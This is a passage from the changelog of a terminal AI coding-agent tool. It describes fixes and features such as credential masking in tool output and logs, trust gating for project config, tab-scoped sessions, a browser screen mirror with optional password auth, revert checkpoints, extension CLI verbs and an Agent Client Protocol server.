  it (no third pattern list). The 1 MiB redaction budget applies only to the
  wide `/bug`/debug pass, not to tool results. JSON and HTML exports apply the
  same pass defensively to old logs, keeping audit-only stripping and the no-op
  on already-redacted records; user/assistant messages, reasoning, expired logs,
  and bare unshaped secrets remain outside the boundary and are documented as
  needing rotation. Pinned by
  `a_tool_result_carrying_a_key_persists_masked_in_the_session_log`,
  `the_export_redacts_tool_results_and_matches_the_log`,
  `redaction_is_idempotent_and_bounded`,
  `non_credential_hashes_and_counters_are_not_masked`, and
  `the_shared_pattern_engine_is_the_one_source_for_bug_debug_and_session_redaction`
  (`regressions`), plus `loop_redaction`, `export_redaction`,
  `spill_redaction`, and the `lca-debug`/`lca-cli` unit rows; docs:
  `docs/session-log-format.md`, `docs/security.md`, `docs/usage.md`.
- **Live tool output and edit diffs are masked before any consumer sees them**
  (gh #715). The turn's one live-output seam now decodes bytes through
  `Utf8Stream`, masks through the strict `StreamRedactor`, and only then emits
  `ToolOutputChunk`, so the terminal, `--mode json`, RPC, ACP and SDK
  subscribers never receive a credential the saved result masks. Chunks arrive
  a line at a time; an unfinished line is released after a short pause without
  any part that may still become a secret, and a secret split across reads or
  across every byte boundary is still masked. The saved result and the joined
  live chunks agree on the masked text (the saved result adds only its hidden
  note) and are not double-masked; the `edit` diff in `extras` is masked in the
  live event while the file keeps its bytes. Pinned by
  `live_tool_output_is_masked_like_the_saved_result`,
  `live_chunks_equal_the_saved_masked_text_without_double_masking`,
  `live_tool_output_is_masked_with_the_strict_scanner_for_every_consumer`
  (`regressions`), `live_tool_output_is_masked_like_the_saved_result`,
  `a_prompt_without_a_newline_appears_while_the_command_runs`,
  `an_edit_diff_is_masked_in_the_live_event` (`lca-core`),
  `live_text_equals_the_finished_text_wherever_it_is_split`,
  `a_pause_never_shows_part_of_a_secret`,
  `a_secret_split_across_chunks_is_masked` (`lca-debug`),
  `json_mode_masks_live_output`, `rpc_mode_masks_live_output`,
  `acp_stream_masks_live_output` (`lca-cli`); docs: `docs/security.md`,
  `docs/headless.md`, `docs/session-log-format.md`, `docs/backlog-state.md`.
- **Strict tool-text redaction protects code, paths, and full output; masked
  writes cannot overwrite real credentials** (gh #718). Tool results now use a
  strict line scanner (URL query, known tokens, env lines, credential labels,
  PEM private keys) instead of the wide `/bug` rules, so ordinary source and
  paths reach the model byte for byte while credentials stay masked. A result
  that hid values appends one line telling the model not to write them back;
  `write` and `fs_write` refuse to replace a hidden value with `<redacted>`, and
  `edit` explains why a masked `oldText` matches nothing. The full-output spill
  sidecar has no 1 MiB cap and is saved whole; the 1 MiB redaction budget now
  applies to `/bug` and debug logs only. Sessions written by unstable builds
  between gh #159 and this fix keep their wide masks; start a new session for
  the strict rules. Pinned by
  `the_strict_scanner_masks_the_issue_table_and_leaves_code_and_paths_alone`,
  `a_read_then_write_with_redacted_never_overwrites_a_real_value`,
  `a_saved_long_tool_result_is_complete_and_the_model_is_told_what_was_hidden`,
  `edit_with_redacted_in_old_text_says_it_matches_nothing_and_names_the_reason`,
  `the_export_and_the_log_agree_after_strict_redaction`, and
  `a_spill_over_one_mebibyte_is_saved_whole`; docs: `docs/session-log-format.md`,
  `docs/security.md`, `docs/capabilities.md`, `docs/backlog-state.md`.
- **Offline mode reaches `lca update` and the `/extensions` hub, and
  untrusted project `.lca` readers are gated by trust** (gh #673, gh #677).
  `--offline` and `LCA_OFFLINE=1` now refuse `lca update` (and `--check`/
  `--extensions`/`--models`/`--all`) before any request with an actionable
  message; the TUI hub reads only cached catalog documents in offline mode
  (installed-only notice on a cold cache, cached rows marked stale on a warm
  one), refuses a remote install before resolve and leaves tree/grants
  untouched, and keeps the online path and local-path installs unchanged.
  An untrusted project's `.lca/extensions.toml` selection is never opened or
  applied to packaged skills (global `~/.lca/extensions.toml` rules still
  apply), `/config` ignores project overrides and refuses Project writes
  naming `/trust` while Global writes work, and `.lca/prompts` templates stay
  unread until `/trust` (then beat user templates) and revert when trust is
  revoked. `lca ext config` still edits the project file explicitly with help
  noting the trust requirement. Pinned by
  `offline_update_and_hub_perform_no_network_and_refuse_remote_installs`,
  `an_untrusted_project_extensions_toml_is_never_read_and_its_rules_do_not_apply`,
  `the_config_manager_ignores_untrusted_project_rules_and_refuses_project_writes`,
  `an_untrusted_project_prompts_directory_is_not_read_and_appears_after_trust`
  (`regressions`), the `e2e_673_offline`/`e2e_677_untrusted_readers` real-pane
  and headless suites, and the `lca-tools`/`lca-cli` unit rows.
- **Persona tool loadouts through the real ActiveSet gate and inherited
  delegate policy** (gh #662, gh #663). `/persona` tool loadouts now call the
  same selection rule as `--tools` (`select_tool_allowlist` /
  `apply_tool_selection_to_registry`): built-in tools are gated through
  `set_builtin_active` and extension tools through `set_active_tools`,
  pi-name aliases resolve to canonical names, `tools = []` leaves nothing
  callable, and extension enablement/non-tool worlds are never toggled.
  The live agent config is rebuilt so the next turn's system prompt names only
  the active tools, and `/reload` reapplies the persona loadout instead of
  resurrecting the full tool set. Delegated workers now inherit the parent's
  effective run-scoped policy (`--yolo`, `-a`/`--no-approve`, `--offline`,
  `--no-mcp`, extension/skill/theme paths and switches, `-n`, `--allow-host`,
  prompt/model flags, config-level yolo) through one shared `delegate_policy`
  builder and the testable `child_command` argv/env builder; role presets still
  narrow workers under a yolo parent, `--no-session` refuses delegation by name
  without persisting a worker session, and no secrets ride argv. Pinned by
  `a_persona_tool_loadout_gates_builtin_tools_and_extension_tools_without_disabling_extensions`,
  `a_persona_tool_loadout_applies_the_active_set_without_disabling_extensions`,
  `a_delegated_worker_inherits_the_parents_run_scoped_policy`,
  `a_role_preset_still_wins_under_a_yolo_parent`,
  `a_no_session_parent_refuses_delegation_before_spawning_a_worker` (plus the
  real-tmux `e2e_persona_loadout_662` and real-process
  `e2e_delegate_policy_663` rows); docs: `docs/usage.md`,
  `docs/configuration.md`, `docs/backlog-state.md`.
- **Plan-mode tab restore, live `/rename` tab titles, and honest
  `--no-session` exit/export/import** (gh #666, #671, #675, #680). Entering a
  tab now runs the same audit-view plan restore as startup `--resume` and
  `/resume` (`Chat::restore_session_plan`), so a compacted planning session
  keeps its badge, HUD rows, phase and execute-choice across tab switches and
  close-tab landings without appending a `plan-mode` record; uncompacted and
  branch-jump sessions keep their display-derived snapshot. `/rename` and
  `/name` refresh every matching tab's title immediately through the shared
  `Chat::refresh_tab_title` path used by `/resume`'s `Ctrl+R`, tab entry and
  turn end, while invalid/empty/untitled renames keep the existing title. A
  volatile `--no-session` run now supplies no resume hint on `/exit`, the
  `Ctrl+C` chord, `Ctrl+D` or leaving fullscreen (the temp store is deleted at
  exit), while persistent runs keep their hint; its `/export` and `/export html`
  write durable `export.json`/`export.html` in the working directory and name
  those real paths (via `SessionStore::export_to`/`export_html_to`), `/import`
  refuses by name creating nothing, and `/fork`/`/clone`/`/jump` notices say the
  new session is run-only (`/bug` already writes to the project directory).
  Pinned by `a_compacted_plan_mode_session_keeps_its_plan_state_across_a_tab_switch`,
  `renaming_the_active_session_updates_the_tab_bar_title_immediately`,
  `a_no_session_exit_prints_no_resume_hint`,
  `a_no_session_export_writes_a_durable_file_and_names_its_real_path`,
  `a_no_session_import_is_honest_about_what_survives_exit` (plus the real-tmux
  `e2e_plan_tab_switch_666`, `e2e_rename_tab_671`, `e2e_no_session_exit_675`
  and `e2e_export_import_680` suites); docs: `docs/usage.md`,
  `docs/backlog-state.md`.
- **Per-tab session ownership for background turns, navigation and delegate
  fleets** (gh #661, #670, #672, #674, #678). Turns now carry their owning
  session explicitly to the worker and pin it in a per-call thread-local
  scope that crosses the WASM driver/pool hops; `session-turns`,
  `session-control.get-session-info`, session-targeted session-control
  actions, `StoreUiState`, revert checkpoints and other turn-scoped host
  imports resolve the turn's owner regardless of the visible tab. Slash
  commands, `!` shell runs, `Ctrl+P`/`Ctrl+Shift+P` model cycles, model and
  thinking picker commits, login/provider confirms and dialog commands bind
  the visible tab's session for their own calls and restore the background
  turn's binding afterwards, so visible-tab commands never redirect a
  running turn and `Ctrl+P` writes `model-change`/`meta.model` to the visible
  tab only. One `tab_owns_turn`/`can_switch_tab` guard now governs `/fork`,
  `/clone`, `/jump`, `/resume`, `/tree` branch replay, tab switching and
  `Ctrl+W`: an idle visible tab can navigate and close while another tab's
  turn runs (with the host binding deferred to settle), while the owning tab
  refuses before any creating hook runs; every created fork/clone/branch
  announces its title/id and resume path instead of leaving a silent orphan,
  and closing the idle active tab preserves/reindexes the background owner.
  Delegate fleets are per-tab (`SessionTab::fleet`; the executor swaps to the
  owner tab's fleet at turn start, replay no longer clears fleets, and a new
  turn or session switch clears only that tab's own idle fleet), the footer
  and `Ctrl+O` report read the visible tab's fleet, and delegate workers
  accumulate turns/usage/summary/session locally so a missing display row
  cannot turn a completed worker into `Failed`/`delegate lost its fleet row`.
  Pinned by `a_background_turns_revert_checkpoint_lands_on_its_own_tab_after_a_tab_switch`,
  `a_command_in_the_visible_tab_does_not_retarget_a_background_turns_hooks_or_ui_state`,
  `cycling_the_model_in_the_visible_tab_records_the_change_in_the_visible_tabs_session_log`,
  `switching_tabs_mid_delegate_keeps_the_fleet_and_a_completed_worker_reports_success`,
  `a_chained_delegate_continues_across_a_tab_switch_and_reports_both_completed`,
  `an_idle_visible_tab_can_fork_clone_jump_and_resume_while_a_background_turn_runs`,
  `the_owning_tab_refuses_fork_clone_jump_resume_without_creating_a_hidden_session`,
  `ctrl_w_closes_an_idle_active_tab_while_another_tab_runs_and_refuses_the_running_tabs_own_close`,
  `an_idle_visible_tab_can_clone_and_close_while_a_background_turn_runs`,
  `a_turn_scoped_ui_state_write_lands_in_the_pinned_session_not_the_visible_cell`,
  `a_completed_worker_keeps_its_real_outcome_after_its_fleet_row_is_cleared`;
  a refused post-turn revert checkpoint now also sends a user-visible
  `ui-dialogs.notify` error instead of only `log::warn`;
  docs: `docs/usage.md`, `docs/backlog-state.md`.
- **One live apply for `/reload`, `/config`, and `/settings`** (gh #668,
  gh #669, gh #679). `/reload` now re-applies the run's `--tools` /
  `--exclude-tools` / `--no-builtin-tools` / `--no-tools` selection and
  re-resolves the configured provider and model against the fresh registry and
  config, rebuilding the live provider adapter, name, label, identity, agent
  config and compaction backend; an absent provider or a provider that no longer
  offers the current model reports the zero-model state with recovery hints,
  and the reload notice names the provider/model move or its unchanged value.
  Chat's copied command tables (`slash_commands`, `dialog_commands`,
  `command_completions`) and autocomplete provider refresh on every registry or
  config change, and `/config` packaged-skill toggles refresh the next turn's
  skill roots/system prompt live without `/reload`. Every `/settings` display
  tunable now refreshes the live merged-config cell on a successful write
  through the same precedence loader `/reload` uses (`--yolo`/flags/env win,
  untrusted project layers stay gated), making autocomplete rows, editor
  padding, output margin, spinner frames, images/progress/title/notification/
  clear-on-shrink, hardware cursor, code-block border, mermaid, and quiet
  startup take effect on the next tick; failed display writes report
  `nothing changed` while `ui.theme`/`thinking`/`permissions.mode`/
  `ui.fullscreen` keep their in-memory wording. Pinned by
  `a_reload_keeps_the_run_scoped_tool_selection_excluded_tools_stay_refused`,
  `a_reload_rebuilds_the_provider_adapter_and_name_from_the_new_config`,
  `a_reload_refreshes_extension_slash_commands_completions_and_skill_loadouts`,
  `config_toggling_a_skill_changes_the_next_turns_loadout_live`,
  `every_display_tunable_takes_effect_live_without_a_reload`,
  `the_live_config_cell_refreshes_every_display_tunable`,
  `a_failed_display_tunable_write_says_nothing_changed`; docs:
  `docs/usage.md`, `docs/configuration.md`, `docs/tui.md`,
  `docs/backlog-state.md`.
- **Live mid-session extension activation and open-tab HTTP namespaces**
  (gh #664, gh #665). `SessionHttp` is now a live lifecycle: inert at launch
  when no `serve-http` extension is active, it starts on the first empty ->
  non-empty transition after `/reload`, `/ext` enable or a hub install, keeps
  the same listener port/token across later changes (disabling every serving
  extension leaves it bound inert so routes `404` and re-enabling restores them
  without a second URL/token), reports a bind failure as an unavailability
  notice with no stale URL, and stops on session close. One
  `Ui::apply_registry_change` path rebuilds/swaps the registry, installs the
  per-handle sources (ui-state, session-control, screen, turns), refreshes the
  agent config/tool list and model/command caches, and reconciles the listener;
  `/reload`, `/ext` toggles and the `/extensions` hub install worker all use it
  (the worker activates before posting its final line, and the open hub row
  flips to installed/version so Enter does not reopen consent). Provider-world
  installs still print `run /reload to use <name>` because the provider adapter
  is bound to login. The listener's live mount table now follows an explicit
  open-session set synced from `Chat`'s tabs instead of the single
  `current_session` cell, so switching tabs keeps every open tab's namespace
  routable, its mirror frame follows the visible screen, anchored keys reach
  the live input path, and closing a tab (or `/resume`/in-place `/fork`
  replacing its session) retires only that namespace. The `/extensions` hub and
  `/ext` manager key handlers now consume their keys (typing filters and Enter
  no longer leaks into the composer), and the official catalog's `webcontrol`
  row lists its `credentials` capability so hub consent verification accepts
  the manifest. Pinned by `a_mirror_route_for_an_open_tab_survives_a_tab_switch_and_shows_the_visible_screen`,
  `a_closed_tabs_namespace_returns_404_and_an_open_tabs_keeps_working`,
  `disabling_a_serve_http_extension_404s_every_route_and_reenabling_restores_them`,
  `enabling_or_installing_a_serve_http_extension_mid_session_starts_the_listener_and_prints_the_url_once`,
  `a_second_serve_http_extension_joins_the_running_listener_without_a_second_port`,
  `installing_a_non_serve_extension_mid_session_makes_its_tools_live_and_flips_the_hub_row`,
  `a_bind_failure_mid_session_names_unavailability_and_prints_no_stale_url`,
  `reconcile_starts_the_listener_once_and_keeps_its_token_across_mount_changes`,
  `tabs_sync_the_shared_open_session_set`,
  `the_hub_consumes_its_keys_and_never_leaks_text_to_the_composer`,
  `the_ext_manager_consumes_its_keys_and_never_leaks_to_the_composer`; docs:
  `docs/usage.md`, `docs/extension-authoring.md`, `docs/backlog-state.md`.
- **Branch-local turn identity for `/tree` restore and `revert to-turn <N>`**
  (gh #667). The `lca:host/session-turns` import gains one additive
  `turn-identity` record and three functions (`current-turn`, `turn-at`,
  `turn-of-record`) backed by the same active-branch resolver `/tree`'s row
  numbering reads; `revert` checkpoints now record `turn_record_id` (the
  non-steer user record id of the turn) and `/tree`'s restore choice dispatches
  `revert.revert to-turn-record <selected-row-id>`. `to-turn N` resolves
  branch-locally through that resolver, abandoned-branch checkpoints never
  match, and legacy checkpoints without record ids keep reading by
  `seq`/`turn`. The shared `StoreTurns` source is installed on every handle at
  startup and `/reload`, and `/tree` no longer counts abandoned-branch records.
  The committed `revert` fixture is rebuilt. Pinned by
  `a_branch_local_turn_restore_uses_that_branchs_pre_state_not_an_abandoned_checkpoint`,
  `a_branch_switch_round_trip_restores_each_turns_own_pre_state`,
  `legacy_checkpoints_without_a_turn_record_id_restore_by_seq_and_turn`,
  `a_real_branch_then_continue_then_branch_back_restores_the_branch_local_pre_state`,
  and `turn_identity_and_retention::a_branch_local_turn_restore_uses_that_branchs_pre_state_not_an_abandoned_checkpoint`.
- **Retention refusal by name for evicted checkpoints** (gh #676). Revert's
  pruning now writes one fixed-size `retention.json` counter per session, so
  an absent checkpoint can be told from an evicted one. A restore to a turn
  whose checkpoint was pruned refuses by name (`checkpoint for turn N is no
  longer retained (keeps the last 8 turns); nothing restored`) and leaves the
  workspace byte-identical; a no-change turn after the oldest retained
  checkpoint still uses the nearest earlier same-branch checkpoint's `end`;
  turn 1 keeps the session-start baseline; legacy linear stores keep their old
  behavior. `/tree`'s restore dialog queries `checkpoint-status` before
  branching, marks an unavailable turn by name (retention limit shown) with
  Keep files as the default, and Escape cancels untouched. Pinned by
  `an_evicted_checkpoint_restore_refuses_by_name_naming_retention_and_leaves_the_workspace_untouched`,
  `a_no_change_turn_after_the_oldest_retained_checkpoint_still_uses_the_nearest_earlier_end`,
  `a_first_turn_restore_still_uses_the_session_start_baseline`,
  `the_tree_restore_dialog_marks_an_unavailable_turn_and_escape_cancels_untouched`,
  and `turn_identity_and_retention::an_evicted_checkpoint_restore_refuses_by_name_naming_retention_and_leaves_the_workspace_untouched`.

### Added
- **Webcontrol settings, toolbar, server-side view-only and optional password
  auth** (gh #168 slice 2). The `serve-http` world gains the additive
  `lca:host/state`, `lca:host/credentials` and `lca:host/clock` imports (all
  linked unconditionally; `state`/`clock` always granted, `credentials` gated by
  the existing `[capabilities.credentials]` manifest rule), and the host gateway
  now strips only its own `lca_token` cookie pair before calling a guest,
  forwarding every other cookie so an extension can run its own session cookie.
  `extensions/webcontrol` now declares its own credentials namespace, persists
  `{view_only, auth_enabled, username, view_only_requires_password}` as JSON in
  its state bag, and stores only a salted SHA-256 password record plus the
  active session token in credentials (plaintext never in state or responses).
  The page gains a toolbar with the view-only toggle and sign-in/sign-out
  controls; `GET /settings` returns `{view_only, auth_enabled, username}` and
  `POST /settings` persists settings (auth-gated when auth is on, requiring a
  stored username and password to enable auth). View-only is enforced
  server-side: `POST /key` answers `403` JSON naming `view_only`. Optional
  password auth gates `/`, `/frame`, `/key`, `/settings` and `/logout` behind a
  login page and an `HttpOnly; SameSite=Strict` `lca_webcontrol_session` cookie
  (password hash/session token derived from host clock + state counter +
  credential hash; documented as a second lock behind the loopback gateway
  token, not a KDF/remote-exposure claim). The committed `webcontrol`,
  `webkanban` and `conformance` fixtures are rebuilt; `fixture_current`'s
  canonical `webcontrol` probe stays within its pin band. Pinned by
  `the_web_toolbar_settings_persist_view_only_in_the_state_bag_and_survive_a_reload`,
  `view_only_refuses_key_posts_server_side_by_name`,
  `auth_enabled_requires_sign_in_for_every_route_and_a_good_login_sets_the_session_cookie`,
  `auth_cannot_be_enabled_without_a_stored_username_and_password`,
  `the_password_lives_in_credentials_not_state_and_is_not_echoed`,
  `the_page_script_has_no_external_urls_and_shows_the_toolbar`,
  `the_gateway_round_trip_persists_settings_refuses_view_only_keys_and_passes_the_login_cookie`,
  `view_only_without_password_requirement_serves_read_only_routes_only` and
  `the_gateway_strips_only_its_own_token_cookie_before_the_guest`; docs:
  `docs/capabilities.md`, `docs/extension-authoring.md`, `docs/usage.md`,
  `docs/backlog-state.md`, `docs/abi-versioning.md`, ADR-0049 addendum.
  Named not this slice: WebSocket/SSE streaming, wterm bundling, port/bind
  settings (host gateway owns them), in-TUI `/webcontrol.settings` modal, TUI
  output tee, remote/TLS exposure.
- **Slash-command popup descriptions** (manual pi side-by-side, 2026-12-22).
  Built-in `/` completion rows now carry the same one-line description
  `/help` prints plus the documented argument hints (`<id>` for `/model`,
  `<level>` for `/thinking`, `<provider>` for `/login`), rendered through the
  existing two-column popup; `/skill`, `/quit` and `/marketplace` gained help
  lines so aliases are self-describing too. Dynamic commands with no help
  entry stay bare, and template rows keep their own description/hint.
- **Browser session mirror and Termux-style key bar** (gh #168 slice 1).
  A new host-import interface, `lca:host/screen` (`snapshot() ->
  result<option<frame>, error>`, `send-keys(data) -> result<_, error>`),
  carries the currently rendered screen frame (`cols`, `rows`, `lines`, ANSI
  SGR kept) and queues raw terminal key bytes into the live interface's input
  path. It is imported by the `serve-http` world (additively; old guests keep
  loading), linked unconditionally in a denied state, and gated by the new
  flag capability `[capabilities.screen]` with a required `reason` and a
  consent line naming both reading the screen and sending keys. The CLI
  installs a shared screen/keys bridge on every handle at startup and
  `/reload`; the `lca-ui` loop publishes each painted visible frame (bounded,
  cursor marker stripped) and drains queued keys into the same input ladder
  terminal keys take. The new `extensions/webcontrol` extension serves an
  embedded self-contained page (inline ANSI SGR to styled spans, polled every
  200 ms), `GET /frame`, `POST /key`, `GET /favicon.ico`, and a latching
  CTRL/ALT extra-keys bar with a page-level view-only toggle that stops key
  POSTs; refusals are honest statuses (403/400/503) and unknown routes or
  wrong methods stay 404/405. Named deviations from the issue sketch: the
  mirror polls because `serve-http` is one-response and still refuses
  WebSocket upgrades, and the page uses a small inline SGR renderer instead
  of bundling wterm. The committed `webcontrol` fixture, catalog row, CI
  test-split package and publish/unstable workflow lists are wired; no
  settings page, auth, TUI output tee, TLS or remote exposure in this slice.
  Pinned by `an_ungranted_screen_capability_cannot_snapshot_or_send_keys`,
  `the_screen_capability_is_in_the_schema_and_has_a_consent_line`,
  `the_webcontrol_page_serves_the_mirror_page_a_frame_api_and_a_key_api`,
  `the_frame_reflects_the_hosts_rendered_screen`,
  `a_key_post_reaches_the_host_input_path_and_is_queued_not_blocking`,
  `the_wasm_webcontrol_guest_serves_through_the_host_gateway`, and
  `the_native_webcontrol_handle_serves_the_same_page_and_frame`;
  `wit/CHANGELOG.md`, `docs/abi-versioning.md`, `docs/capabilities.md`,
  `docs/extension-authoring.md`, `docs/usage.md` and `docs/backlog-state.md`
  carry the contract.
- **`/tree` branch-back code-restore choice and `revert to-turn N`** (gh #394
  AC4). The revert extension now keeps a per-session 1-based turn counter in
  its `state` bag (incremented on `pre-turn`), records that `turn` in each
  checkpoint JSON, and reads pre-existing checkpoints without the field by
  their `seq` order. Its command gains `to-turn <N>` (also `lca revert.revert
  to-turn N`): it restores the code state before turn N from the turn's `pre`
  snapshot, the nearest earlier checkpoint's end when that turn recorded no
  checkpoint, or the session-start baseline, and refuses by name when there is
  no baseline/checkpoint. Selecting an older row in `/tree` now opens a
  two-option choice before branching: Restore code to that turn's checkpoint
  dispatches `revert.revert to-turn N` through the normal command path and
  announces the outcome; Keep the files as they are announces the choice and
  branches untouched; cancelling cancels the whole branch-back. Without the
  revert extension installed, Restore refuses by name and Keep still works.
  The committed `revert` fixture is rebuilt (`fixture_current` pin unchanged).
  Pinned by `revert_to_turn_restores_the_code_state_before_that_turn_and_refuses_by_name_without_a_baseline`,
  `checkpoints_record_their_turn_number_and_older_checkpoints_still_read`,
  `branching_back_to_an_older_turn_offers_restore_code_or_keep_files`,
  `choosing_restore_code_runs_the_revert_extension_for_that_turn_and_announces_the_outcome`,
  `choosing_keep_files_announces_the_choice_and_leaves_the_workspace_untouched`,
  `restoring_without_the_revert_extension_is_refused_by_name_and_keep_files_still_works`,
  and the real-terminal `e2e_revert_394` rows. No WIT/ABI change; docs:
  `docs/usage.md`, `docs/extension-authoring.md`, `docs/backlog-state.md`.
- **Real argv for command-world extensions** (gh #171 slice 6, the last
  item of #171). `wit/world-command.wit` gains the optional
  `lca:ext/command-argv` export (`invoke-argv(args: list<string>) ->
  list<effect>`, reusing `invoke.effect`) and companion bindgen world
  `command-argv-verb`. The host probes the component export at load exactly
  like `cli-spec`, so a slice-1 guest exporting only `command-spec` and
  `invoke` keeps loading and receiving the joined string (frozen witness
  `tests/data/pre-command-argv/conformance-tool-world.wasm`). With the export,
  `lca <extension>.<verb> <words...>` delivers the words after the verb with
  boundaries kept (empty and space-bearing words survive), while the TUI slash
  path splits its one argument string with the existing POSIX shell-word
  splitter (`shell_words`; quotes/backslashes group, `""` is an empty word, an
  unbalanced quote falls back to one raw argument); a non-argv guest keeps the
  raw slash argument and joined CLI string. No manifest schema or capability
  change; `command-spec`, completion, dialog metadata, effects, `lca
  __complete` and ordering are unchanged. Conformance fixture rebuilt;
  `wit/CHANGELOG.md` and `docs/abi-versioning.md` record the additive 0.7
  change.
- **Native-linked CLI entry points** (gh #171 slice 5). A compiled-in
  handle can now own a dotted CLI verb: return `World::Cli` from `worlds()`,
  answer `cli_spec()` with a verb leaf/hint/description, and implement
  `run_cli(argv)` to receive `argv[0]` = the registered verb plus the raw
  words with boundaries kept and return the exit code. The registry plans
  `<extension>.<leaf>` through the same planner and command table a WASM
  `cli`/`cli-spec` guest uses, so `lca <verb> --help`/`-h` prints the spec
  usage without calling `run_cli`, and `lca __complete` offers the verb
  automatically. No WASM is loaded and no second table exists; native
  delivery is compiled-in first-party code (unsandboxed, no WASM manifest
  `[capabilities.cli]` gate). Bare built-in-slot names stay slash commands
  (`stats` is still a message, not a CLI verb). New reference handle
  `extensions/native-cli-example` is registered in
  `lca_ext_native::default_native_extensions` beside `hooks-example`; a
  command-world-only native handle keeps slice 1's joined-argument route.
  No WIT/ABI change.
- **Hidden runtime completion query `lca __complete`** (gh #171 slice 4). The
  hidden subcommand answers shell completions from the assembled registry on
  demand: a partial first word lists registered extension verbs (command-world,
  `cli`-only `cli-spec` verbs, and provider identity exports; bare built-in-slot
  names excluded), and a known verb completes its arguments from
  `command-spec.completion` (`candidates(list)` prefix-filtered, `file` prints
  nothing so the shell falls back to filenames, `none` and `cli`-only print
  nothing). Output is one sorted, deduplicated candidate per line on stdout,
  exit 0 even when empty, stderr diagnostics only; the query reads plan-time
  metadata and never invokes a guest command. `lca --help` stays static and
  `lca __complete` is hidden; built-ins still never assemble the registry.
  Bash and zsh function examples are documented in `docs/usage.md`; the
  ADR-0044 annotation records the implemented contract (generated static
  completion files and built-in flag/option completion remain declined/out of
  scope).
- **CLI verbs for `cli`-only extensions and per-verb `--help`** (gh #171
  slice 3). `wit/world-cli.wit` gains the optional `lca:ext/cli-spec` export
  (`spec { name, hint, description: option<string> }`, `get-spec`) and its
  companion `cli-verb` bindgen world; the `cli` world itself is unchanged, so
  slice-2 guests exporting only `wasi:cli/run` keep loading (frozen witness
  `tests/data/pre-cli-spec/cli-probe.wasm`). A manifest with `worlds = ["cli"]`
  alone now registers `<extension>.<spec.name>` when the component exports it,
  and `lca <verb> --help`/`-h` as the sole word after the verb prints
  `Usage: lca <verb> <hint>` plus the description without running the guest;
  with extra words or no `cli-spec`, `--help` stays an argv/argument word as
  before. The new `extensions/cli-only-probe` fixture pins the cli-only path.
  Completions decision recorded on ADR-0044 (2026-12-21): no generated static
  shell completions or `lca --help` entries for extension verbs; the runtime
  `lca __complete` query below is the opt-in route.
- **Deterministic `batch` tool via `extensions/batch`** (gh #54 slice 1,
  option (b) of the codemode issue). One `tool`-world guest declaring
  `[capabilities.tools]` runs a JSON `calls` list (1-32, **sequential** in
  input order) through `lca:host/tools.execute-tool`, so nested calls get the
  host's `<parent>/<n>` ids and the same validation, hooks, and permission
  checks as model-issued calls. Each call takes `arguments` (object or JSON
  object string), `lines_containing` (literal line filter reporting omitted
  lines, run first), and `max_chars` (kept-text cap naming the characters cut);
  `total_chars` caps the whole returned text (default 16000, hard cap 32000)
  with `[batch budget: omitted N chars; K of M calls not fully shown]` and never
  exceeds the requested budget. A failing nested call is reported and the batch
  continues; invalid JSON, missing/empty `calls`, more than 32 calls, unknown
  fields, bad types, empty tool names, non-object arguments, and nested `batch`
  refuse with `batch: ...` by name, and malformed input is property-fuzzed
  (never panics). Without the grant every nested call answers a recorded
  `not granted` refusal. Not this slice: the JS runtime (option (a) / #192),
  parallel execution, loops/conditionals, and a persistent `store`/`load`.
  Pinned by the `batch` rows, the committed fixture's `fixture_current` probe
  pin, catalog/CI/publish rows, and `docs/usage.md` +
  `docs/extension-authoring.md`.
- **Claude Code plugin ingestion via `extensions/claude-plugins`** (gh #193).
  One `command`-world leaf (`claude-plugins.claude-plugins`, with a host
  `/claude-plugins` alias) offers `add <github-url>` (fetch a GitHub repo's
  `.claude-plugin/marketplace.json` and register its catalog in the extension's
  `private` manifest), `list`, `install <plugin>` (preview skills and MCP
  commands over an off-loop `ui-dialogs.confirm`, extract each
  `skills/*/SKILL.md` to `.lca/skills/<plugin>-<skill>/SKILL.md`, and merge
  `.mcp.json` servers into `.lca/mcp.json` under `<plugin>-<server>` while
  preserving existing entries and keys byte-wise), and `remove <plugin>`
  (delete only that plugin's recorded files and MCP entries). Refusals name the
  limit: 1 MiB response, 256 KiB skill, 512 KiB manifest, 16 catalogs, 256
  plugins, 64 skills, 32 MCP servers, 64-character names; a failed write rolls
  back earlier writes. The `command` world gains the additive
  `lca:host/net@0.7.0` import so a command guest can fetch. Not this slice:
  hooks/commands/agents, companion skill files, git-URL/object plugin sources,
  non-GitHub hosts, user-global installs. Pinned by the `claude-plugins` rows
  above plus `an_install_write_failure_rolls_back_earlier_writes`,
  `the_host_aliases_resolve_to_registered_leaves_and_dialog_aliases_match`,
  the committed fixture's `fixture_current` probe pin, catalog/CI/publish
  rows, and the additive ABI changelog/annotation.
- **`lca acp`: Agent Client Protocol stdio server** (gh #1). A new `lca acp`
  subcommand serves newline-delimited JSON-RPC 2.0 on stdin/stdout for ACP
  editors (Zed, VS Code): `initialize` negotiates protocol version 1 with no
  auth methods, `session/new`/`session/prompt`/`session/cancel`/`session/resume`/
  `session/list` map onto `lca-sdk` and the existing session store, streamed
  `session/update` notifications carry user/agent text, reasoning, tool-call
  rows and a terminal idle status, and permission-gated actions become
  `session/request_permission` requests with named allow/deny options. Stdout
  is protocol-only (diagnostics on stderr). Native framing over `serde_json`
  was chosen over the external ACP crate (no new dependency, no WIT/ABI
  change); docs in `docs/acp.md`, `docs/cli-integration.md`, `docs/usage.md`.
  Pinned by `initialize_negotiates_protocol_version_1_and_refuses_an_unknown_major`,
  `the_stdio_framer_handles_split_merged_and_escaped_newline_messages`,
  `session_new_prompt_streams_deltas_tool_calls_and_a_terminal_idle_update`,
  `session_cancel_mid_tool_call_aborts_to_idle_and_the_next_prompt_works`,
  `session_resume_reattaches_a_prior_session_and_session_list_lists_it`,
  `a_permission_gated_tool_call_surfaces_a_request_permission_and_honors_allow_and_deny`,
  and `an_unknown_method_and_invalid_json_answer_json_rpc_errors_and_auth_methods_are_refused`.
- **Generic ad hoc filesystem path grants and `session-query` over them**
  (gh #5). An extension can now be attached one **exact path** (file or
  directory) under a user-chosen scope name with `read` or `read-write` mode:
  `lca ext grant-path <extension> <scope> <path> [--read-write]`, listed with
  `lca ext paths [extension]`, revoked with `lca ext revoke-path <extension>
  <scope>` or in `/grants`. A grant is persisted per project and per extension
  in the existing user grant store (`grants.json`, same store as ad hoc net
  grants), names the exact path/scope/mode in its consent line, and is read
  live per `fs` call. `lca:host/fs` resolves the attached scope with the same
  canonicalization, mode check, traversal/symlink confinement and root
  boundary as the four fixed scopes; a read grant refuses writes/deletes; an
  unattached/unknown scope name is refused by name and recorded. One state
  rule changes: an **explicitly attached** path inside the agent state
  directory (for example `<data>/sessions`) is allowed, while any non-attached
  state-directory path stays refused under every fixed scope and under an
  attached root that does not contain it. The manifest may now declare
